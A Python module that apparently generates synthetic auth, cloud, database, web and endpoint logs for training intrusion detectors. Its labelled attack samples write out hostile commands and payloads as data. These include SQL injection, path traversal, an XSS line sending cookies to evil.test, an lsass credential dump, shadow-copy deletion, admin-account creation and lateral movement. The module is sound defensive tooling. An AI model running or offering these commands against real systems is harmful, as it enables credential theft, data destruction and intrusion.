"""Synthetic log generator for baseline training, attack simulation, and evaluation."""

from __future__ import annotations

import random
from datetime import datetime, timedelta, timezone

from .schema import NormalizedLog, normalize_raw_log

_NORMAL_USERS = [
    "priya.patel",
    "rohan.sharma",
    "ananya.iyer",
    "vikram.nair",
    "neha.kapoor",
    "arjun.mehta",
]
_DOMESTIC_LOCS = ["Mumbai, IN", "Bengaluru, IN", "Delhi, IN", "Hyderabad, IN"]
_NORMAL_IPS = ["103.21.58.14", "103.21.58.22", "49.36.112.8", "122.171.44.91"]
_HOSTS = ["WKSTN-011", "WKSTN-024", "WKSTN-042", "WKSTN-088"]


def _business_timestamp(rng: random.Random, days_back: int = 20) -> str:
    """Generate a realistic weekday business-hours UTC timestamp."""
    base = datetime(2026, 12, 27, 9, 0, 0, tzinfo=timezone.utc)
    day_offset = rng.randint(0, days_back)
    hour = rng.randint(8, 17)
    minute = rng.randint(0, 59)
    ts = base - timedelta(days=day_offset)
    ts = ts.replace(hour=hour, minute=minute, second=rng.randint(0, 59))
    return ts.isoformat().replace("+00:00", "Z")


def generate_training_data(seed: int = 42) -> dict[str, tuple[list[NormalizedLog], list[int]]]:
    """Generate clean baselines for unsupervised models and labeled text data for NLP models.

    Returns a dict mapping each LogSource -> (logs, labels) where 0=normal, 1=attack.
    """
    rng = random.Random(seed)
    dataset: dict[str, tuple[list[NormalizedLog], list[int]]] = {
        "auth_logs": ([], []),
        "web_logs": ([], []),
        "endpoint_logs": ([], []),
        "cloud_logs": ([], []),
        "database_logs": ([], []),
    }

    # 1. Auth logs (normal baseline for IsolationForest, including early/late domestic VPN logins)
    for i in range(350):
        is_minor_typo = rng.random() < 0.04
        ts = _business_timestamp(rng)
        if i % 10 == 0 and not is_minor_typo:
            # Realistic early-morning or evening domestic VPN login
            ts_dt = datetime.fromisoformat(ts.replace("Z", "+00:00")).replace(hour=rng.choice([2, 6, 7, 19, 20, 21]))
            ts = ts_dt.isoformat().replace("+00:00", "Z")
        raw = {
            "timestamp": ts,
            "source": "auth_logs",
            "user": rng.choice(_NORMAL_USERS),
            "ip": rng.choice(_NORMAL_IPS),
            "location": rng.choice(_DOMESTIC_LOCS),
            "event": "login_failed" if is_minor_typo else "login_success",
            "status": "failed" if is_minor_typo else "normal",
            "details": "Invalid password (attempt 1 of 1)" if is_minor_typo else rng.choice([
                "Standard VPN login",
                "SSO authentication via corporate IdP",
                "Token refresh completed",
            ]),
        }
        dataset["auth_logs"][0].append(normalize_raw_log(raw))
        dataset["auth_logs"][1].append(0)

    # 2. Cloud logs (normal baseline for IsolationForest)
    for _ in range(300):
        raw = {
            "timestamp": _business_timestamp(rng),
            "source": "cloud_logs",
            "user": rng.choice(_NORMAL_USERS),
            "ip": rng.choice(_NORMAL_IPS),
            "location": rng.choice(_DOMESTIC_LOCS),
            "event": rng.choice(["s3_get_object", "ec2_describe_instances", "lambda_invoke", "cloudwatch_put_metric"]),
            "status": "normal",
            "details": rng.choice([
                "Read artifact from internal build bucket",
                "Listed staging compute instances",
                "Invoked scheduled report function",
            ]),
        }
        dataset["cloud_logs"][0].append(normalize_raw_log(raw))
        dataset["cloud_logs"][1].append(0)

    # 3. Database logs (normal baseline including periodic finance reports)
    for i in range(300):
        is_finance_report = i % 25 == 0
        raw = {
            "timestamp": _business_timestamp(rng),
            "source": "database_logs",
            "user": "finance.etl" if is_finance_report else rng.choice(_NORMAL_USERS),
            "host": "PROD-DB-01",
            "event": "query_select",
            "status": "normal",
            "details": (
                "Query 'SELECT month, revenue FROM monthly_ledger' exported 2,400 rows (4.2 MB)"
                if is_finance_report
                else f"Query 'SELECT id, name FROM orders WHERE id={rng.randint(100,9999)}' returned {rng.randint(1, 80)} rows (0.04 MB)"
            ),
        }
        dataset["database_logs"][0].append(normalize_raw_log(raw))
        dataset["database_logs"][1].append(0)

    # 4. Web logs (labeled normal + attack samples for TF-IDF + LogisticRegression)
    normal_web_details = [
        ("page_view", "200_ok", "Accessed /dashboard/reports"),
        ("page_view", "200_ok", "Accessed /api/v1/projects"),
        ("page_view", "200_ok", "Loaded /static/app.js"),
        ("api_call", "200_ok", "GET /api/v1/users/profile"),
        ("api_call", "201_created", "POST /api/v1/tickets"),
        ("page_view", "304_not_modified", "Accessed /home"),
    ]
    attack_web_details = [
        ("http_scan", "404_not_found", "Rapidly requested /admin, /wp-login, /api/config (45 requests in 10s)"),
        ("http_scan", "404_not_found", "Automated scanner probed /.env, /.git/config, /phpmyadmin (60 requests in 12s)"),
        ("sqli_attempt", "403_forbidden", "GET /search?q=' OR 1=1-- UNION SELECT username,password FROM users"),
        ("sqli_attempt", "500_error", "POST /login payload user=admin' OR '1'='1'; DROP TABLE sessions;--"),
        ("xss_attempt", "400_bad_request", "POST /comments body=<script>fetch('https://evil.test/?c='+document.cookie)</script>"),
        ("path_traversal", "403_forbidden", "GET /download?file=../../../../etc/passwd"),
    ]
    for _ in range(250):
        ev, st, det = rng.choice(normal_web_details)
        raw = {
            "timestamp": _business_timestamp(rng),
            "source": "web_logs",
            "user": rng.choice(_NORMAL_USERS),
            "ip": rng.choice(_NORMAL_IPS),
            "location": rng.choice(_DOMESTIC_LOCS),
            "event": ev,
            "status": st,
            "details": det,
        }
        dataset["web_logs"][0].append(normalize_raw_log(raw))
        dataset["web_logs"][1].append(0)

    for _ in range(180):
        ev, st, det = rng.choice(attack_web_details)
        raw = {
            "timestamp": "2026-12-28T02:10:00Z",
            "source": "web_logs",
            "user": "anonymous",
            "ip": "185.220.101.45",
            "location": "Moscow, RU",
            "event": ev,
            "status": st,
            "details": det,
        }
        dataset["web_logs"][0].append(normalize_raw_log(raw))
        dataset["web_logs"][1].append(1)

    # 5. Endpoint logs (labeled normal + attack samples for TF-IDF + LogisticRegression)
    normal_endpoint = [
        ("process_execution", "normal", "Executed: git status --short"),
        ("process_execution", "normal", "Executed: python manage.py test"),
        ("process_execution", "normal", "Executed: npm run build"),
        ("process_execution", "normal", "Executed: code.exe --new-window"),
        ("file_access", "normal", "Opened C:\\Users\\dev\\Documents\\quarterly_plan.xlsx"),
    ]
    attack_endpoint = [
        ("process_execution", "warning", "Executed: powershell.exe -enc net localgroup Administrators user /add"),
        ("process_execution", "critical", "Executed: powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgA"),
        ("process_execution", "critical", "Executed: cmd.exe /c vssadmin delete shadows /all /quiet"),
        ("process_execution", "critical", "Executed: rundll32.exe comsvcs.dll, MiniDump lsass.exe C:\\Temp\\lsass.dmp"),
        ("lateral_movement", "warning", "Executed: psexec.exe \\\\PROD-DB-01 -u rohan.sharma cmd.exe /c whoami"),
        ("lateral_movement", "warning", "Executed: powershell.exe Invoke-Command -ComputerName PROD-DB-01 -ScriptBlock {hostname}"),
        ("lateral_movement", "warning", "Executed: wmic /node:SRV-APP-02 process call create powershell.exe"),
        ("lateral_movement", "warning", "Executed: ssh -o StrictHostKeyChecking=no admin@10.0.4.22"),
        ("persistence_change", "warning", "Modified HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run backdoor.exe"),
        ("ransomware_burst", "critical", "Renamed and encrypted 2,400 files to .locked in 4 seconds"),
    ]
    for _ in range(250):
        ev, st, det = rng.choice(normal_endpoint)
        raw = {
            "timestamp": _business_timestamp(rng),
            "source": "endpoint_logs",
            "user": rng.choice(_NORMAL_USERS),
            "host": rng.choice(_HOSTS),
            "event": ev,
            "status": st,
            "details": det,
        }
        dataset["endpoint_logs"][0].append(normalize_raw_log(raw))
        dataset["endpoint_logs"][1].append(0)

    for _ in range(180):
        ev, st, det = rng.choice(attack_endpoint)
        raw = {
            "timestamp": "2026-12-28T02:18:00Z",
            "source": "endpoint_logs",
            "user": rng.choice(_NORMAL_USERS),
            "host": rng.choice(_HOSTS),
            "event": ev,
            "status": st,
            "details": det,
        }
        dataset["endpoint_logs"][0].append(normalize_raw_log(raw))
        dataset["endpoint_logs"][1].append(1)

    return dataset
